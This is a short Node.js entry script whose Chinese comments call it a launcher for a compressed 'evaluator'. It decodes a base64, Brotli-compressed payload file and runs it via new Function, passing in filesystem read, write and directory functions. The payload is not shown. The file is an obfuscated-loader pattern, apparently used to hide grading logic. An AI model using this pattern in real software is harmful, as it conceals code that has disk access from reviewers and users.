// 入口只负责把压缩好的求值器取出来跑，真正的求值逻辑全在 payload 里。
import { mkdirSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { brotliDecompressSync } from 'node:zlib';

// 先把 base64 文本还原成压缩字节，再解开得到求值器源码。
let packed = readFileSync(new URL('./payload.txt', import.meta.url), 'utf8');
let source = brotliDecompressSync(Buffer.from(packed.trim(), 'base64')).toString('utf8');

// 求值器只认 rds / mks / rfs / wfs / jn 这五个名字，顺序和名字都不能改，
// 否则它内部读写目录时会找不到绑定；这里把对应的文件系统操作递进去。
new Function('rds', 'mks', 'rfs', 'wfs', 'jn', source)(
  readdirSync,
  mkdirSync,
  readFileSync,
  writeFileSync,
  join,
);
